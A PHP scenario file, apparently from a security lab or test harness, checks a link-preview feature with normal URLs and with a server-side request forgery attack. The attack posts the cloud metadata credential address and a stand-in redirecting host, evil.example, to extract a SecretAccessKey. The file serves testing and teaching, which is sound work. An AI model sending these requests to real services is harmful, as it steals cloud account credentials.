<?php

declare(strict_types=1);

use Lab\Scenario;
use Lab\Visitor;

return new Scenario(
    'Preview a link',
    normalUse: static fn(Visitor $visitor): bool
        => $visitor->post(['url' => 'http://blog.example/'])->get('title') === 'Ten rides along the coast'
        && $visitor->post(['url' => 'http://blog.example/old'])->get('title') === 'Ten rides along the coast',
    attack: static function (Visitor $visitor): ?string {
        $addresses = [
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/shop',
            // Answers with a redirect to the address above.
            'http://evil.example/',
        ];
        foreach ($addresses as $address) {
            $title = (string) $visitor->post(['url' => $address])->get('title');
            if (str_contains($title, 'SecretAccessKey')) {
                return "the cloud account of the shop: $title";
            }
        }

        return null;
    },
);
